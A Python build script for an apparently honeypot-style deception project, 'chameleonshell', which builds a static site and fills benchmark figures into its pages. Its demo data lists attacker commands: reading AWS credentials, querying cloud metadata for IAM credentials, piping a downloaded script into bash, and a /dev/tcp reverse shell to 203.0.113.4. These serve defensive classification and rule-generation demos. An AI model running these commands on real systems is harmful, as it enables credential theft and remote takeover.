"""
Builds the published site, and keeps every number in the pages and documents true.

    python scripts/build_pages.py                 build _site/ for https://<user>.github.io/chameleonshell/
    python scripts/build_pages.py --base-path /   build for the root of a host
    python scripts/build_pages.py --refresh       write the numbers of benchmarks/results.json into frontend/,
                                                  pages/ and *.md, and record the demo data again

The build stops when a page or document shows a number that is not in results.json. The site has no
server: the engine is packed into engine/engine.pack and runs in the browser with Pyodide, which is
downloaded once at a fixed version and checked against its SHA-256. If Node is installed, the Python
files are compiled as well (compile_engine.mjs), and the engine starts about three times faster.
"""
import argparse
import datetime
import hashlib
import html
import io
import json
import re
import shutil
import subprocess
import sys
import tarfile
import urllib.request
import zipfile
from pathlib import Path
from typing import Any, Dict, List, Tuple

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

FRONTEND = ROOT / "frontend"
RESULTS = ROOT / "benchmarks" / "results.json"
DEMO = FRONTEND / "assets" / "demo.json"
PAGES: List[Tuple[Path, List[str]]] = [
    (FRONTEND / "index.html", ["index.html", "404.html"]),
    (ROOT / "pages" / "lab.html", ["lab/index.html"]),
    (ROOT / "pages" / "architecture.html", ["architecture/index.html"]),
    (ROOT / "pages" / "benchmarks.html", ["benchmarks/index.html"]),
    (ROOT / "pages" / "privacy-policy.html", ["privacy/index.html", "privacy-policy/index.html"]),
    (ROOT / "pages" / "terms-of-service.html", ["terms/index.html", "terms-of-service/index.html"]),
]
DOCUMENTS = [ROOT / "README.md", ROOT / "DOCUMENTATION.md"]
ROUTES = {"/": "", "/lab": "lab/", "/architecture": "architecture/", "/benchmarks": "benchmarks/", "/privacy": "privacy/", "/terms": "terms/"}
MOVED = ["whitepaper/index.html", "paper/index.html"]           # old addresses of the benchmark page

PYODIDE = "314.0.8"
PYODIDE_URL = f"https://registry.npmjs.org/pyodide/-/pyodide-{PYODIDE}.tgz"
PYODIDE_SHA256 = "9a52704e0ae5b07aaacb8e4fed9f1658e8024694a078695ea45ac79dee4cefcb"
PYODIDE_FILES = ["pyodide.mjs", "pyodide.asm.mjs", "pyodide.asm.wasm", "python_stdlib.zip", "pyodide-lock.json"]
SERVER_ONLY = {"main.py", "config.py", "ssh_honeypot_server.py"}


# ---------------------------------------------------------------- numbers

def metrics(results: Dict[str, Any]) -> Dict[str, str]:
    """Every number that a page or document may show, by name, ready to print."""
    from backend.service import DeceptionService
    from backend.telemetry_sandbox import ATTACK_CAMPAIGNS
    hosts, classifier, rules = results["hosts"], results["classifier"], results["rules"]
    made = datetime.date.fromisoformat(results["made"])
    m: Dict[str, str] = {"made": f"{made.day} {made:%B %Y}", "processor": re.sub(r"\((R|TM)\)", "", results["machine"]["processor"]), "cowrie.version": hosts["cowrie"]["version"]}
    engine = hosts["chameleonshell"]
    steps = engine["replay"]["steps_total"] / len(engine["replay"]["campaigns"])
    for name, host in {"engine": engine, "cowrie": hosts["cowrie"], "ubuntu": hosts["ubuntu"], "static": results["static"]}.items():
        probes = host["consistency"]
        m[f"consistency.{name}"] = f"{probes['passed']} of {probes['total']}"
        m[f"consistency.{name}.percent"] = f"{100 * probes['passed'] / probes['total']:.0f}%"
        if "replay" in host:
            replay = host["replay"]
            m[f"depth.{name}"] = f"{replay['mean_depth']:.1f} steps"
            m[f"depth.{name}.percent"] = f"{100 * replay['mean_depth'] / steps:.0f}%"
            m[f"steps.{name}"] = f"{replay['steps_passed']} of {replay['steps_total']}"
            m[f"campaigns.{name}"] = f"{replay['completed']} of {len(replay['campaigns'])}"
            for key, campaign in replay["campaigns"].items():
                m[f"campaign.{key}.{name}"] = f"{campaign['depth']} of {campaign['steps']}"
        if "round_trip" in host:
            m[f"roundtrip.{name}"], m[f"roundtrip.{name}.p95"] = f"{host['round_trip']['p50']:.1f} ms", f"{host['round_trip']['p95']:.1f} ms"
    m["steps.mean"] = f"{steps:.0f} steps"
    m["cloud.engine"] = f"{engine['cloud']['passed']} of {engine['cloud']['total']}"
    control = hosts["ubuntu"]["campaign_checks"]
    m["control.steps"], m["control.cloud_steps"] = f"{control['passed']} of {control['total']}", str(len(control["failed"]))
    for part in ("shell", "classifier", "rules"):
        m[f"time.{part}"], m[f"time.{part}.p95"] = f"{results['engine'][part]['p50']:.2f} ms", f"{results['engine'][part]['p95']:.2f} ms"
    m["commands"] = str(results["engine"]["commands"])
    m["shells.cases"], m["shells.same"] = str(results["shells"]["scripts"]), f"{results['shells']['same']} of {results['shells']['scripts']}"
    for half in ("held_out", "development"):
        for name in ("technique", "parent_technique", "tactic", "first_technique", "first_tactic"):
            m[f"{half}.{name}"] = f"{classifier[half][name]:.1f}%"
        m[f"{half}.scripts"], m[f"{half}.techniques"], m[f"{half}.found"] = str(classifier[half]["scripts"]), str(classifier[half]["techniques"]), f"{classifier[half]['found_per_script']:.1f}"
    m["ordinary"], m["ordinary.commands"] = str(classifier["ordinary"]["rated_high"]), str(classifier["ordinary"]["commands"])
    m["robust.scripts"], m["robust.errors"] = str(classifier["robustness"]["scripts"]), str(classifier["robustness"]["internal_errors"])
    m["rules.commands"] = f"{rules['commands_with_rules']} of {rules['commands']}"
    for tool in ("snort", "nftables", "iptables", "modsecurity"):
        m[f"rules.{tool}"] = f"{rules[tool]['rules']} accepted" if rules[tool]["accepted"] else "not accepted"
        m[f"rules.{tool}.version"] = rules[tool].get("version", "").split("-")[0]
    m["rules.blocked"] = f"{rules['modsecurity']['attacks_refused']} of {rules['modsecurity']['attacks']}"
    m["rules.passed"] = f"{rules['modsecurity']['requests_passed']} of {rules['modsecurity']['requests']}"
    service = DeceptionService("numbers")
    catalogue = service.tactics()
    m["inodes"], m["techniques"], m["tactics"] = str(service.tree()["nodes"]), str(len(catalogue["techniques"])), str(len(catalogue["tactics"]))
    for key, campaign in ATTACK_CAMPAIGNS.items():
        m[f"option.{key}"] = f"{campaign['name']} ({len(campaign['commands'])} commands)"
    return m


def fill(text: str, values: Dict[str, str], where: str) -> str:
    """Writes the values into <tag data-metric="name">value</tag>, data-bar="name" style="width: value"
    and, in Markdown, <!--name-->value<!--/-->."""
    def value(name: str) -> str:
        if name not in values:
            raise SystemExit(f"[FAIL] {where}: there is no number called {name}")
        return values[name]

    text = re.sub(r'(<[a-z0-9]+\b[^>]*\bdata-metric="([\w.]+)"[^>]*>)[^<]*', lambda m: m.group(1) + html.escape(value(m.group(2)), quote=False), text)
    text = re.sub(r'(\bdata-bar="([\w.]+)" style="width: )[^;"]*', lambda m: m.group(1) + value(m.group(2)), text)
    return re.sub(r"(<!--([a-z][\w.]*)-->).*?(<!--/-->)", lambda m: m.group(1) + value(m.group(2)) + m.group(3), text)


def sources() -> List[Path]:
    return [page for page, _ in PAGES] + [path for path in DOCUMENTS if path.exists()]


def refresh() -> None:
    results = json.loads(RESULTS.read_text(encoding="utf-8"))
    DEMO.write_text(json.dumps(record_demo(results), indent=1, ensure_ascii=False) + "\n", encoding="utf-8", newline="\n")
    values = metrics(results)
    for path in sources():
        before = path.read_text(encoding="utf-8")
        after = fill(before, values, path.name)
        if after != before:
            path.write_text(after, encoding="utf-8", newline="\n")
            print(f"[OK]   {path.relative_to(ROOT)}")


# ---------------------------------------------------------------- demo data

KILL_CHAIN = [
    ("RECONNAISSANCE", "uname -a && cat /etc/os-release"),
    ("NETWORK DISCOVERY", "ss -tulpn && ip route show"),
    ("CREDENTIALS IN FILES", "cat /home/ubuntu/.aws/credentials"),
    ("CLOUD METADATA", "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/prod-eks-worker-nodes-role"),
    ("DOWNLOAD AND EXECUTION", "curl -s http://203.0.113.4/bot.sh | bash"),
]
RULE_EXAMPLES = {
    "download": ("SNORT 3", "snort3", "wget http://203.0.113.4/bins/scan.sh -O /tmp/scan.sh"),
    "credentials": ("MODSECURITY", "modsecurity", "cat /home/ubuntu/.aws/credentials"),
    "shell": ("NFTABLES", "nftables", "bash -i >& /dev/tcp/203.0.113.4/4444 0>&1"),
}


def record_samples() -> Dict[str, Any]:
    """The answers to the sample commands of the home page, each on a new host. The page shows them until the engine runs."""
    from backend.service import DeceptionService
    samples = {}
    for command in sample_commands():
        answer = DeceptionService("sample").execute(command, "both")
        run, record, rules = (answer["chameleonshell"][name] for name in ("execution", "mitre", "synthesized_rules"))
        samples[command] = {
            "chameleonshell": {
                "execution": {name: run[name] for name in ("terminal", "exit_code", "path_taken")},
                "mitre": {**{name: record[name] for name in ("tactic_name", "technique_id", "technique_name")}, "matches": [match["technique_id"] for match in record["matches"]]},
                "synthesized_rules": {name: rules[name] for name in ("snort3", "modsecurity", "nftables", "iptables", "reason")},
            },
            "static": {"execution": {"terminal": answer["static"]["execution"]["terminal"]}},
        }
    return samples


def sample_commands() -> List[str]:
    return [html.unescape(command) for command in re.findall(r'class="probe-chip" data-cmd="([^"]+)"', (FRONTEND / "index.html").read_text(encoding="utf-8"))]


def record_demo(results: Dict[str, Any]) -> Dict[str, Any]:
    """What the pages show without a running engine: one session, three rules and the four recorded scenes."""
    from backend.mitre_classifier import ActiveDefenseRuleSynthesizer, MITRESequenceProfiler
    from backend.service import DeceptionService
    from backend.telemetry_sandbox.benchmark_evaluator import SCENARIOS
    service, chain = DeceptionService("demo"), []
    for title, command in KILL_CHAIN:
        answer = service.execute(command, "chameleonshell")["chameleonshell"]
        run, record, rules = answer["execution"], answer["mitre"], answer["synthesized_rules"]
        chain.append({"title": title, "command": command, "path": f"FAST PATH, EXIT CODE {run['exit_code']}" if run["path_taken"] == "fast_path" else "SLOW PATH",
                      "tactic": f"{record['tactic_id']}: {record['tactic_name']}", "technique": f"{record['technique_id']}: {record['technique_name']}", "risk": f"{record['cumulative_risk_score']:.0f} / 100",
                      "rule": rules["snort3"] or rules["modsecurity"] or rules["nftables"] or f"No rule: {rules['reason']}"})
    examples = {key: {"target": target, "command": command, "rule": DeceptionService.synthesize(command)[kind]} for key, (target, kind, command) in RULE_EXAMPLES.items()}
    scenes = {}
    for key, (title, _) in SCENARIOS.items():
        profiler, count = MITRESequenceProfiler(), 0
        for step in results["hosts"]["chameleonshell"]["scenarios"][key]:
            count += ActiveDefenseRuleSynthesizer.synthesize_rules(profiler.classify_command(step["command"], "203.0.113.4"))["rule_count"]
        scenes[key] = {"title": title, "source": "Recorded over SSH", "rules": f"{count} rule{'' if count == 1 else 's'}", **{name: results["hosts"][name]["scenarios"][key] for name in ("chameleonshell", "cowrie")}}
    return {"killchain": chain, "rules": examples, "samples": record_samples(), "scenarios": scenes}


# ---------------------------------------------------------------- site

def runtime(cache: Path) -> Path:
    """The Pyodide files, downloaded once."""
    folder = cache / f"pyodide-{PYODIDE}"
    if all((folder / name).exists() for name in PYODIDE_FILES):
        return folder
    with urllib.request.urlopen(PYODIDE_URL, timeout=180) as answer:
        data = answer.read()
    if hashlib.sha256(data).hexdigest() != PYODIDE_SHA256:
        raise SystemExit("[FAIL] The Pyodide package does not have the expected checksum.")
    folder.mkdir(parents=True, exist_ok=True)
    with tarfile.open(fileobj=io.BytesIO(data)) as package:
        for name in PYODIDE_FILES:
            (folder / name).write_bytes(package.extractfile(f"package/{name}").read())
    return folder


def pack_engine(target: Path) -> None:
    """The Python packages of the engine, without the parts that need a server."""
    with zipfile.ZipFile(target, "w") as packed:
        for path in sorted((ROOT / "backend").rglob("*.py")):
            if path.name not in SERVER_ONLY:
                entry = zipfile.ZipInfo(path.relative_to(ROOT).as_posix(), (2026, 1, 1, 0, 0, 0))
                packed.writestr(entry, path.read_bytes(), zipfile.ZIP_DEFLATED, 9)


def publish(text: str, base: str) -> str:
    """Puts the paths below the base path and tells the scripts that there is no server."""
    text = text.replace("</head>", f'  <script>window.__BASE_PATH__ = "{base.rstrip("/")}"; window.__HOSTED__ = true;</script>\n</head>')
    text = re.sub(r'(href|src)="/(css|js|assets)/', lambda m: f'{m.group(1)}="{base}{m.group(2)}/', text)
    return re.sub(r'href="(/[a-z-]*)"', lambda m: f'href="{base}{ROUTES[m.group(1)]}"', text)


def write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8", newline="\n")


def build(base: str, out: Path, cache: Path) -> None:
    from backend.service import DeceptionService
    base = f"/{base.strip('/')}/" if base.strip("/") else "/"
    values = metrics(json.loads(RESULTS.read_text(encoding="utf-8")))
    stale = [path.name for path in sources() if fill(path.read_text(encoding="utf-8"), values, path.name) != path.read_text(encoding="utf-8")]
    if stale:
        raise SystemExit(f"[FAIL] {', '.join(stale)}: numbers differ from benchmarks/results.json. Run: python scripts/build_pages.py --refresh")
    if set(sample_commands()) != set(json.loads(DEMO.read_text(encoding="utf-8"))["samples"]):
        raise SystemExit("[FAIL] assets/demo.json does not have the answers to the sample commands. Run: python scripts/build_pages.py --refresh")
    if out.exists():
        shutil.rmtree(out)
    for folder in ("css", "js", "assets"):
        shutil.copytree(FRONTEND / folder, out / folder)
    for source, targets in PAGES:
        text = publish(source.read_text(encoding="utf-8"), base)
        for name in targets:
            write(out / name, text)
    target = f"{base}benchmarks/"
    for name in MOVED:
        write(out / name, f'<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><title>Moved</title><link rel="icon" type="image/svg+xml" href="{base}assets/favicon.svg"><meta http-equiv="refresh" content="0; url={target}"></head><body><a href="{target}">Benchmarks</a></body></html>\n')
    write(out / "assets" / "attack-matrix.json", json.dumps(DeceptionService("build").tactics()))
    write(out / ".nojekyll", "")
    engine = out / "engine"
    engine.mkdir()
    for name in PYODIDE_FILES:          # download managers take files that end in .zip away from the page
        shutil.copy(runtime(cache) / name, engine / name.replace(".zip", ".pack"))
    pack_engine(engine / "engine.pack")
    node = shutil.which("node")
    if node:
        subprocess.run([node, str(ROOT / "scripts" / "compile_engine.mjs"), str(engine)], check=True)
    else:
        print("[NOTE] Node is not installed, so the Python files are not compiled and the engine starts more slowly.")
    size = (engine / "engine.pack").stat().st_size
    files = [path for path in out.rglob("*") if path.is_file()]
    print(f"[OK]   {out}: {len(files)} files, {sum(path.stat().st_size for path in files) / 1e6:.1f} MB, engine {size / 1e3:.0f} KB, base path {base}")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--base-path", default="/chameleonshell/")
    parser.add_argument("--out-dir", type=Path, default=ROOT / "_site")
    parser.add_argument("--cache", type=Path, default=ROOT / "data", help="where the Pyodide download is kept")
    parser.add_argument("--refresh", action="store_true")
    options = parser.parse_args()
    if options.refresh:
        refresh()
    else:
        build(options.base_path, options.out_dir.resolve(), options.cache)


if __name__ == "__main__":
    main()
